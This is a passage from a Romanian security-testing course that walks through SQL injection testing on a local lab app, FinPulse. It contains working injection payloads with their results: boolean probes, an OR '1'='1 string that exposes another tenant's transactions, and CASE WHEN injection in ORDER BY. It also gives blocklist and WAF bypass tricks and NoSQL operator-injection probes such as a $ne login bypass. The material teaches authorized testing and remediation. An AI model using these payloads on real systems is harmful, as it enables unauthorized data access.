HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 30,
  "tenants": "t-alpha t-beta",
  "ids": "9020 9030 9019 9018 9017 9029 9016 9015 9028 9014 9027 9013 9012 9026 9011 901
0 9009 9025 9008 9007 9024 9006 9005 9023 9004 9022 9003 9002 9021 9001"
}
```

- `status=completed` (baseline): 12 tranzacții, toate `t-alpha`.
- `status=completed' AND '1'='1`: **tot 12**. Dacă input-ul ar fi fost tratat ca text, nicio tranzacție nu ar fi avut această stare ciudată; faptul că rezultatul este identic cu baseline-ul arată că `AND '1'='1'` a fost **evaluat** ca o condiție SQL.
- `status=completed' AND '1'='2`: **zero** rezultate. Condiția falsă anulează totul. Contrastul 12/0 între două valori care, ca text, ar fi trebuit să dea amândouă zero, este dovada unei injecții booleene, chiar și într-o aplicație care nu ar afișa erori.
- `status=x' OR '1'='1` cu `limit=100`: **30** de rezultate, de la **ambii** tenanți (`t-alpha t-beta`), inclusiv 9021–9030 ale Org Beta. Aceasta este dovada de impact: Alice citește tranzacțiile altei companii.

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "status=completed" \
  -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 12,
  "tenants": "t-alpha",
  "ids": "9019 9017 9016 9014 9012 9011 9009 9007 9006 9004"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='1" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=completed' AND '1'='2" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "status=x' OR '1'='1" --data-urlencode "limit=100" -H \
  "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid status"
}
```

- Baseline-ul este identic (12 tranzacții). Toate variantele injectate primesc `400 Invalid status`: validarea pe enum oprește valoarea la intrare, iar interogarea parametrizată ar fi tratat-o oricum ca text.
:::

### 3.4 De ce `OR '1'='1` anulează și filtrul de tenant

![Fig. 7 — Precedența operatorilor: de ce OR „sare” peste filtrul de tenant](/images/sessions/security-testing-owasp/sec_s5/fig07_precedence.png)
<span class="image-caption">**Fig. 7** — Precedența operatorilor: de ce OR „sare” peste filtrul de tenant:</span>

- Interogarea rezultată este `WHERE tenantId='t-alpha' AND description LIKE '%%' AND status='x' OR '1'='1'`.
- În SQL, `AND` are prioritate față de `OR`. Expresia se citește deci `(tenantId='t-alpha' AND … AND status='x') OR ('1'='1')`.
- Partea din dreapta este mereu adevărată, deci **fiecare rând** din tabelă trece filtrul, indiferent de tenant.
- Aceeași cauză face ca `COUNT(*)` să întoarcă 30: aplicația folosește același `WHERE` și pentru total.
- **Concluzia:** filtrul de tenant pus în **aceeași** interogare cu un parametru injectabil nu protejează nimic. Izolarea între tenanți trebuie să reziste și la o injecție (de exemplu, prin *Row-Level Security* în PostgreSQL sau prin conturi de bază de date separate), nu doar la cereri „cuminți”.

### 3.5 Contextele care nu au apostrof: `ORDER BY` și `LIMIT`

În `sort`, valoarea este un **identificator**. Nu trebuie să închizi niciun șir: orice expresie validă ajunge direct în `ORDER BY`. Sonda sigură este o expresie `CASE WHEN` care sortează după `amount` dacă o condiție este adevărată și după `id` dacă este falsă. Dacă **ordinea** rezultatelor se schimbă după condiție, ai controlul asupra interogării, fără să extragi niciun bit de date.

::: info 🧪 Laborator FinPulse: ORDER BY și LIMIT, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "sort=amount" \
  --data-urlencode "order=asc" --data-urlencode "limit=5" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=1 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=2 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9001 9002 9003 9004 9005"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "sort=nonexistent" \
  -H "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: no such column: nonexistent",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' ORDER BY none
xistent desc LIMIT 10 OFFSET 0"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3000/api/v1/transactions" --data-urlencode "limit=abc" -H \
  "Authorization: Bearer $TOKEN"
HTTP 500

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "internal_error",
  "message": "SQLITE_ERROR: no such column: abc",
  "sql": "SELECT id, tenantId, createdAt, description, counterparty, amount, currency, s
tatus FROM transactions WHERE tenantId='t-alpha' AND description LIKE '%%' ORDER BY crea
tedAt desc LIMIT abc OFFSET 1"
}
```

- `sort=amount&order=asc`: primele cinci tranzacții sunt cele mai mari plăți (sume negative): 9018, 9006, 9014, 9002, 9010.
- `sort=(CASE WHEN 1=1 THEN amount ELSE id END)`: **aceeași** ordine. Condiția adevărată a ales coloana `amount`.
- `sort=(CASE WHEN 1=2 THEN amount ELSE id END)`: ordinea devine 9001, 9002, 9003, 9004, 9005, adică după `id`. Ordinea se schimbă **doar** din cauza condiției: aceasta este injecția booleană în `ORDER BY`, demonstrată fără niciun apostrof.
- `sort=nonexistent`: `500` cu `no such column: nonexistent`, iar câmpul `sql` arată din nou interogarea întreagă.
- `limit=abc`: `500` cu `no such column: abc`. Pentru SQL, `abc` fără apostrofuri este un identificator, deci și contextul numeric acceptă expresii. Observă și `OFFSET 1`: când calculul `(page-1)*limit` dă `NaN`, codul vulnerabil pune în interogare valoarea brută a lui `page`, o a doua cale de injecție în același loc.

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "sort=amount" \
  --data-urlencode "order=asc" --data-urlencode "limit=5" -H \
  "Authorization: Bearer $TOKEN"
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 20,
  "tenants": "t-alpha",
  "ids": "9018 9006 9014 9002 9010"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=1 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode \
  "sort=(CASE WHEN 1=2 THEN amount ELSE id END)" --data-urlencode "order=asc" \
  --data-urlencode "limit=5" -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "sort=nonexistent" \
  -H "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "Invalid sort column"
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G \
  "http://localhost:3001/api/v1/transactions" --data-urlencode "limit=abc" -H \
  "Authorization: Bearer $TOKEN"
HTTP 400

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "error": "bad_request",
  "message": "limit must be an integer 1-100"
}
```

- Sortarea legitimă funcționează identic. Orice valoare din afara allowlist-ului (`id`, `createdAt`, `amount`, `status`, `counterparty`) primește `400 Invalid sort column`; `limit=abc` primește `400 limit must be an integer 1-100`.
:::

> 💡 Știai că? Detecția prin `CASE WHEN` în `ORDER BY` este una dintre tehnicile descrise în OWASP WSTG-INPV-05 tocmai pentru că funcționează și când aplicația nu afișează nicio eroare. Pentru tester este perfectă: nu citește date, nu modifică nimic și produce o dovadă vizuală (ordinea listei) pe care o poate înțelege oricine din echipă.

![Fig. 8 — Analiza diferențială: același parametru, sonde diferite, semnale diferite](/images/sessions/security-testing-owasp/sec_s5/fig08_differential.png)
<span class="image-caption">**Fig. 8** — Analiza diferențială: același parametru, sonde diferite, semnale diferite:</span>

- Pe orizontală, sondele trimise în `status`; pe verticală, `total` din răspuns, cu culoarea codului de stare.
- În **vulnerabil**: baseline 12, `'` → eroare, `''` → 0, `AND '1'='1` → 12, `AND '1'='2` → 0, `OR '1'='1` → 30.
- În **securizat**: baseline 12, toate sondele → `400`, niciodată mai mult de 12 rezultate.
- Graficul este exact ce pui într-un raport de vulnerabilitate sau într-o prezentare pentru echipă: un model de răspuns care **nu** poate fi explicat dacă input-ul ar fi tratat ca text.
- **Concluzia:** o singură cerere este o anecdotă; un tabel de sonde cu răspunsurile lor este o dovadă.

### 3.6 Raportul

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-501 – SQL Injection în parametrii `status`, `search`, `sort`, `order`, `page` și `limit` ai `GET /api/v1/transactions`; un analist citește tranzacțiile tuturor tenanților**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A03:2021 / A05:2025 Injection · CWE-89 Improper Neutralization of Special Elements used in an SQL Command · WSTG-INPV-05 · impact A01 (acces între tenanți) · suplimentar CWE-209 (interogarea și eroarea SQL în răspuns) |
| Severitate | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Prioritate propusă | P1 – date financiare ale altor clienți, exploatare cu un singur parametru |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000`; curl 8.x, jq 1.7 |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst) |

**Pași de reproducere:**

1. Autentifică-te ca Alice și păstrează token-ul (`POST /api/v1/auth/login`).
2. Trimite `GET /api/v1/transactions?status=completed`: 12 rezultate, toate `t-alpha` (baseline).
3. Trimite `status=completed'` (URL-encoded `completed%27`): `500` cu `SQLITE_ERROR: unrecognized token` și interogarea completă în câmpul `sql`.
4. Trimite `status=completed' AND '1'='1` și apoi `status=completed' AND '1'='2`: 12, respectiv 0 rezultate.
5. Trimite `status=x' OR '1'='1` cu `limit=100`: 30 de rezultate, inclusiv tranzacțiile 9021–9030 ale Org Beta.
6. Trimite `sort=(CASE WHEN 1=1 THEN amount ELSE id END)` și `sort=(CASE WHEN 1=2 THEN amount ELSE id END)`: ordinea rezultatelor se schimbă după condiție.

**Rezultat așteptat:** valorile invalide pentru `status`, `sort`, `order`, `limit`, `page` sunt respinse cu `400`; `search` este tratat ca text; răspunsul nu conține niciodată rânduri ale altui tenant, mesaje ale bazei de date sau textul interogării.

**Rezultat obținut:** toți cei șase parametri ajung concatenați în interogare. Logica interogării poate fi controlată (contrast boolean, `ORDER BY` condiționat), iar filtrul de tenant este anulat (dovezi: transcrierile din 3.2–3.5).

**Impact:** orice utilizator autentificat, inclusiv un `viewer`, poate citi toate tranzacțiile tuturor clienților FinPulse (sume, contrapărți, descrieri). Pe un motor care permite instrucțiuni multiple sau funcții de sistem, aceeași vulnerabilitate ar putea permite și modificarea datelor; testul s-a oprit intenționat la dovada de citire.

**Recomandare de remediere:**
1. Interogări parametrizate pentru toate valorile (`tenantId`, `search`, `status`, `limit`, `offset`).
2. `ORDER BY` construit dintr-un allowlist de coloane și o direcție `ASC`/`DESC` aleasă de server.
3. Validare de tip și interval: `status` enum, `limit` întreg 1–100, `page` întreg pozitiv, `search` maximum 100 de caractere, parametrii repetați respinși.
4. Erori generice (`400`/`500` cu `correlationId`), fără mesajul bazei de date și fără interogare (Sesiunea 2).
5. Apărare în adâncime pentru izolarea tenanților: Row-Level Security sau un cont de bază de date fără acces la datele altor tenanți.

**Retest:** în `FINPULSE_MODE=secure`, toate sondele primesc `400` cu mesaje generice, `search` cu apostrof întoarce `200` cu zero rezultate, nicio cerere nu întoarce rânduri `t-beta`; testele `injection.spec.ts` trec în proiectul `secure` → **remediat (verificat)** (rularea `security-gates` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

> 💡 Știai că? Vectorul folosește `VI:N` pentru că am demonstrat doar citirea. Dacă un pentester autorizat ar arăta că poate și modifica date (de exemplu, pe PostgreSQL cu instrucțiuni multiple), vectorul ar deveni `VI:H` și scorul ar urca. Rămâi la ce ai demonstrat și menționează explicit, la impact, ce nu ai încercat și de ce.

::: danger ⚖️ Doar pe medii autorizate
Te-ai oprit la dovada minimă: un rând al altui tenant. Nu ai încercat `UNION SELECT` pe tabela de utilizatori, nu ai citit parole, nu ai modificat nimic. Aceasta este regula și pe un proiect real: **dovada, nu exploatarea**. Dacă echipa cere o demonstrație mai amplă, ea se face de către un pentester, cu acord scris, pe o copie a datelor.
:::

## Capitolul 4: Remedierea SQL Injection — ce funcționează și ce doar pare să funcționeze 🛠️

::: info 🧠 Perspectivă
Testerul nu scrie remedierea, dar trebuie să o poată **evalua**. Când primești ticketul înapoi cu „fixed”, întrebarea nu este „mai merge payload-ul meu?”, ci „mai poate funcționa **vreun** payload în acest context?”. Răspunsul îl dai citind diff-ul (code review) și rulând din nou întreaga matrice de sonde, nu doar cererea din raport.
:::

### 4.1 Interogarea parametrizată, pas cu pas

![Fig. 9 — Interogarea parametrizată: structura se compilează separat de valori](/images/sessions/security-testing-owasp/sec_s5/fig09_parameterized.png)
<span class="image-caption">**Fig. 9** — Interogarea parametrizată: structura se compilează separat de valori:</span>

- **(1)** Aplicația trimite motorului **șablonul** cu locuri rezervate: `… WHERE tenantId = ? AND description LIKE ? AND status = ?`.
- **(2)** Motorul îl analizează și construiește planul de execuție. În acest moment structura este fixată: trei comparații legate prin `AND`.
- **(3)** Aplicația **leagă** valorile: `t-alpha`, `%Stripe%`, `x' OR '1'='1`.
- **(4)** Valorile sunt folosite doar ca date: motorul caută o tranzacție a cărei stare este literal șirul `x' OR '1'='1` și nu găsește niciuna.
- **Concluzia:** nicio valoare, oricât de „periculoasă”, nu mai poate schimba structura, pentru că structura a fost decisă înainte ca valoarea să existe.

Codul securizat din laborator face exact acest lucru:

```javascript
// SECURE: type validation, allowlists, bound parameters
if (status !== '' && !STATUS_ENUM.includes(status)) return badRequest(res, 'Invalid status');
if (!SORT_ALLOWLIST.includes(sort)) return badRequest(res, 'Invalid sort column');
if (!['asc', 'desc'].includes(String(order).toLowerCase())) return badRequest(res, 'Invalid sort order');
if (!/^\d{1,3}$/.test(limit) || Number(limit) < 1 || Number(limit) > 100) return badRequest(res, 'limit must be an integer 1-100');
const params = [tenant, `%${search}%`];
let where = 'WHERE tenantId = ? AND description LIKE ?';
if (status !== '') { where += ' AND status = ?'; params.push(status); }
const items = db.all(
  `SELECT ${TX_COLUMNS} FROM transactions ${where} ORDER BY ${sort} ${order.toLowerCase() === 'asc' ? 'ASC' : 'DESC'} LIMIT ? OFFSET ?`,
  params.concat([Number(limit), (Number(page) - 1) * Number(limit)]),
);
```

La code review, verifici trei lucruri: (1) în textul SQL nu mai apare **nicio** valoare venită din cerere în afară de `sort`, iar `sort` a trecut prin allowlist chiar înainte; (2) direcția este aleasă de server (`'ASC'`/`'DESC'`), nu copiată; (3) `limit` și `offset` sunt legate ca numere. `%` din jurul lui `search` face parte din valoare, nu din structură: este în regulă.

### 4.2 Aceeași regulă, în limbajele pe care le folosești

| Limbaj / bibliotecă | Varianta sigură | Capcana de căutat la review |
|---|---|---|
| Node.js `pg` | `pool.query('… WHERE id = $1', [id])` | `pool.query('… WHERE id = ' + id)` sau template literal cu `${id}` |
| Node.js Sequelize / Knex | `Model.findAll({ where })`, `knex.raw('… = ?', [v])` | `sequelize.query('…' + v)`, `knex.raw()` cu `${v}` în text, `Sequelize.literal(v)` |
| Prisma | `prisma.$queryRaw` folosit ca template etichetat (valorile devin parametri) | `prisma.$queryRawUnsafe('… ' + id)` |
| Java JDBC | `PreparedStatement ps = c.prepareStatement("… WHERE id = ?"); ps.setLong(1, id);` | `Statement.executeQuery("… " + id)` |
| Java JPA / Hibernate | `em.createQuery("… WHERE c.email = :e").setParameter("e", e)` | HQL/JPQL concatenat: `"… WHERE c.email = '" + e + "'"` |
| Python `sqlite3` / `psycopg` | `cur.execute("… WHERE id = ?", (id,))` / `%s` cu tuplu | `cur.execute(f"… {id}")`, `"…" % id` |
| Python Django | `Model.objects.filter(email=e)`, `.raw("… %s", [e])` | `.raw(f"…{e}")`, `.extra(where=[…])` cu valori lipite |

> 💡 Știai că? În Python, `cur.execute("… WHERE id = %s" % id)` și `cur.execute("… WHERE id = %s", (id,))` arată aproape la fel, dar primul este concatenare (operatorul `%` aplicat pe șir), iar al doilea este parametrizare (al doilea argument al funcției). La review, caută **virgula**.

### 4.3 Contextele care nu pot fi parametrizate: allowlist

Placeholder-ele leagă **valori**, nu **identificatori**. Pentru `ORDER BY`, numele tabelelor sau lista coloanelor exportate, singura soluție corectă este o mapare fixă pe server, de la ce poate cere clientul la ce intră în SQL:

```javascript
const SORT_COLUMNS = { date: 'createdAt', amount: 'amount', status: 'status', counterparty: 'counterparty', id: 'id' };
const col = SORT_COLUMNS[req.query.sort ?? 'date'];
if (!col) return badRequest(res, 'Invalid sort column');
const dir = String(req.query.order ?? 'desc').toLowerCase() === 'asc' ? 'ASC' : 'DESC';
const sql = `SELECT … FROM transactions WHERE tenantId = ? ORDER BY ${col} ${dir} LIMIT ? OFFSET ?`;
```

Valoarea care ajunge în text vine **întotdeauna** din maparea serverului, niciodată din cerere. Observă că varianta din laborator folosește direct `sort` după verificarea `SORT_ALLOWLIST.includes(sort)`: este echivalentă, dar maparea are un avantaj (numele publice ale câmpurilor pot fi diferite de numele coloanelor, deci schema bazei nu este expusă).

### 4.4 „Remedieri” care nu sunt remedieri

![Fig. 10 — Straturile de apărare: ce oprește injecția și ce doar o îngreunează](/images/sessions/security-testing-owasp/sec_s5/fig10_defense_layers.png)
<span class="image-caption">**Fig. 10** — Straturile de apărare: ce oprește injecția și ce doar o îngreunează:</span>

- **Straturile verzi elimină cauza:** interogări parametrizate, allowlist pentru identificatori, validare de tip și interval.
- **Straturile albastre limitează impactul:** cont de bază de date cu privilegii minime (fără `DROP`, fără acces la alte scheme), Row-Level Security pentru tenanți, erori generice care nu ajută atacatorul.
- **Straturile gri detectează sau încetinesc:** WAF, monitorizare, alerte pe rate mari de `500`. Utile, dar ocolibile.
- **Stratul roșu este o iluzie:** escaparea manuală și blocklist-urile de cuvinte (`OR`, `SELECT`, `--`).
- **Concluzia:** când ticketul vine cu o remediere doar din straturile gri sau roșii, îl redeschizi, cu explicația din tabelul de mai jos.

| „Remediere” propusă | De ce nu este suficientă | Cum o demonstrezi ca tester |
|---|---|---|
| `status.replace(/'/g, '')` | Contextele fără apostrof rămân deschise (`ORDER BY`, `LIMIT`); strică date legitime (`O'Brien`) | sonda `CASE WHEN` în `sort`, `limit=abc` |
| Escaparea apostrofului cu `\'` | Depinde de motor și de setul de caractere; în SQLite, `\` nu este caracter de escape | `''` față de `\'` pe motorul real |
| Blocklist `OR`, `SELECT`, `--` | Se ocolește cu `\|\|`, `CASE`, comentarii `/**/`, majuscule, encoding | o sondă echivalentă fără cuvintele blocate |
| Validare doar în frontend (dropdown) | Clientul controlează cererea (granița TB1, Sesiunea 1) | aceeași cerere direct cu `curl` |
| Ascunderea erorilor (`200` cu listă goală) | Injecția booleană rămâne; doar detecția devine mai grea | contrastul `AND '1'='1` / `AND '1'='2` |
| Regulă WAF | Ocolibilă și dependentă de configurație; nu repară codul | sondă rescrisă (`OR 2>1`) pe mediul de test cu WAF |
| „Folosim ORM, deci suntem protejați” | Doar API-ul standard al ORM-ului este protejat; interogările raw nu | căutarea `query(`, `raw(`, `literal(` în cod |

![Foto 2 — Linguri-sită de bucătărie](/images/sessions/security-testing-owasp/photos/sec_s5_sieves.jpg)
<span class="image-caption">**Foto 2** — Linguri-sită de bucătărie. Un blocklist este o sită: oprește bucățile mari pe care le-ai prevăzut, dar lasă să treacă tot ce este mai mic decât ochiurile ei. Un allowlist este un recipient închis cu o singură deschidere, de forma exactă a ceea ce aștepți. Sursa: Vis M, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Kitchen_sieves.jpg).</span>

### 4.5 Principiul privilegiului minim pentru contul bazei de date

Chiar și după remediere, întrebarea „ce s-ar fi putut întâmpla?” rămâne relevantă pentru severitate și pentru apărarea în adâncime. Contul cu care aplicația se conectează la baza de date ar trebui să poată face **doar** ce face aplicația: `SELECT`/`INSERT`/`UPDATE` pe tabelele ei, fără `DROP`, fără `CREATE`, fără acces la alte baze, fără funcții de sistem (`COPY … PROGRAM` în PostgreSQL, `xp_cmdshell` în SQL Server, `LOAD_FILE` în MySQL). Ca tester, ceri această informație echipei (nu o testezi prin atac) și o notezi în raport: ea schimbă diferența dintre „citire de date” și „preluarea serverului”.

### 4.6 Retestul complet

Un retest corect are trei părți:

1. **Matricea de sonde** pe **fiecare** parametru, nu doar pe cel din raport (Capitolul 8 o automatizează cu un fuzzer table-driven).
2. **Funcționalitatea legitimă:** baseline-ul din 3.1 trebuie să dea exact aceleași rezultate. O remediere care strică sortarea va fi „reparată” mai târziu, de obicei în grabă și din nou greșit.
3. **Datele legitime cu caractere speciale:** o căutare după `O'Brien`, `50%`, `a_b`, `Ș` și diacritice trebuie să funcționeze. În `LIKE`, `%` și `_` sunt metacaractere: o căutare după `50%` care întoarce „tot” nu este o injecție (structura nu se schimbă), dar este un bug funcțional de raportat separat (lipsa escapării `ESCAPE '\'` pentru `LIKE`).

![Foto 3 — Un vingalac (composing stick) din lemn, folosit la culesul manual al literelor](/images/sessions/security-testing-owasp/photos/sec_s5_composing.jpg)
<span class="image-caption">**Foto 3** — Un vingalac („composing stick”) din lemn, folosit de tipografi la culesul manual al literelor. Lungimea rândului este fixată înainte să fie așezată vreo literă; tipograful doar umple locurile. Interogarea parametrizată funcționează la fel: forma este stabilită de programator, iar valorile utilizatorului doar ocupă locurile rezervate. Sursa: Edinburgh City of Print, Wikimedia Commons, licență CC BY 2.0 (https://commons.wikimedia.org/wiki/File:Wooden_composing_stick.jpg).</span>

::: warning 🕵️ Ochiul de Tester: Citește diff-ul, nu doar descrierea
Când un dezvoltator scrie „am adăugat validare”, deschide pull request-ul și caută trei semne: (1) dacă textul SQL mai conține `${…}`, `+ variabilă +` sau f-string-uri cu valori din cerere; (2) dacă allowlist-ul se aplică **înainte** de construirea textului, pe toate căile de cod (inclusiv exportul CSV care refolosește aceeași funcție); (3) dacă există un test automat nou. Un comentariu de review de tipul „`order` intră încă direct în `ORDER BY` pe linia 142” valorează mai mult decât zece retesturi manuale.
:::

## Capitolul 5: NoSQL Injection — când JSON-ul devine interogare 🍃

::: info 🧠 Perspectivă
„Nu folosim SQL, deci nu avem SQL Injection” este adevărat, dar irelevant. Bazele de date de documente (MongoDB, CouchDB, Firestore, Elasticsearch) nu primesc un text de interogare, ci un **obiect**. Iar API-urile moderne primesc tot obiecte: corpuri JSON. Dacă aplicația pune obiectul primit de la client direct în filtrul bazei de date, clientul nu mai trimite o **valoare** de căutat, ci o **interogare** întreagă. Nu trebuie să închizi niciun apostrof: e suficient să trimiți `{"$ne": null}` în locul unui șir.
:::

### 5.1 Ce se schimbă față de SQL

În SQL, granița dintre cod și date este o problemă de **sintaxă**: apostroful închide șirul și restul devine cod. În MongoDB granița este o problemă de **tip**. Un filtru ca acesta:

```javascript
// VULNERABIL (tiparul clasic din aplicațiile Node.js + MongoDB)
const user = await db.collection('users').findOne({
  email: req.body.email,
  password: req.body.password,
});
```

funcționează corect cât timp `req.body.email` și `req.body.password` sunt **șiruri**. Dar JSON-ul permite și obiecte. Dacă atacatorul trimite `"password": {"$ne": null}`, filtrul devine „parola este diferită de null”, adică adevărat pentru orice utilizator care are o parolă. Nimic nu a fost „spart” la nivel de sintaxă: aplicația a primit exact structura pe care a cerut-o motorul, doar că structura a fost aleasă de client.

Familia NoSQL Injection are trei forme pe care trebuie să le recunoști:

| Formă | Exemplu de sondă | Ce dovedește | Unde o întâlnești |
|---|---|---|---|
| **Operator injection** | `{"email": {"$ne": null}}`, `{"$gt": ""}`, `{"$in": [...]}` | filtrul acceptă operatori, nu doar valori | corpuri JSON, query string-uri parsate ca obiecte (`email[$ne]=`) |
| **Câmpuri injectate** | `{"tier": "gold"}`, `{"$or": [{}]}` | clientul alege **după ce** se filtrează | orice endpoint care trimite corpul întreg în `find()` |
| **JavaScript pe server** | `{"$where": "…"}`, `$function`, `mapReduce` | motorul evaluează cod trimis de client | MongoDB cu JavaScript pe server activat; aplicații vechi |

> 💡 Știai că? În Express, un query string ca `?email[$ne]=x` era transformat automat în obiectul `{ email: { $ne: 'x' } }` de parserul „extended” (biblioteca `qs`), implicit în Express 4. Express 5 a schimbat parserul implicit în „simple”, tocmai pentru că atât de multe aplicații erau vulnerabile fără să știe. Ca tester, încearcă ambele forme: JSON în corp și paranteze pătrate în URL.

### 5.2 Laborator: căutarea de clienți

Endpoint-ul `POST /api/v1/customers/search` primește un e-mail și întoarce clientul cu acel e-mail. În modul vulnerabil, laboratorul folosește un mic motor compatibil cu operatorii MongoDB (`lab/src/minimongo.js`: `$eq`, `$ne`, `$gt`, `$regex`, `$in`, `$or` etc.; `$where` este refuzat, laboratorul nu evaluează cod). Codul rutei vulnerabile are o singură linie importantă:

```javascript
const items = minimongo.find(state.customers, b); // VULNERABLE: client object used as the query (and no tenant filter)
```

Corpul cererii (`b`) **este** interogarea. Observă și comentariul: lipsește și filtrul de tenant. Sondele tale vor arăta ambele probleme.

::: info 🧪 Laborator FinPulse: NoSQL operator injection, modul vulnerabil
Fiecare cerere salvează răspunsul în `/tmp/fp.json`, iar filtrul `jq` din variabila `F` afișează compact `id tenantId email` pentru fiecare client (sau eroarea):

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ F='if .error then {error, message} else {total, items: [.items[] | "\(.id) \(.tenantId) \(.email)"]} end'

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/customers/search" -H \
  "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"email":"billing@contoso.example"}'
HTTP 200

qa@finpulse-lab:~$ jq "$F" /tmp/fp.json
{
  "total": 1,
  "items": [
    "cus-a-01 t-alpha billing@contoso.example"
  ]
}

qa@finpulse-lab:~$ curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -X POST \
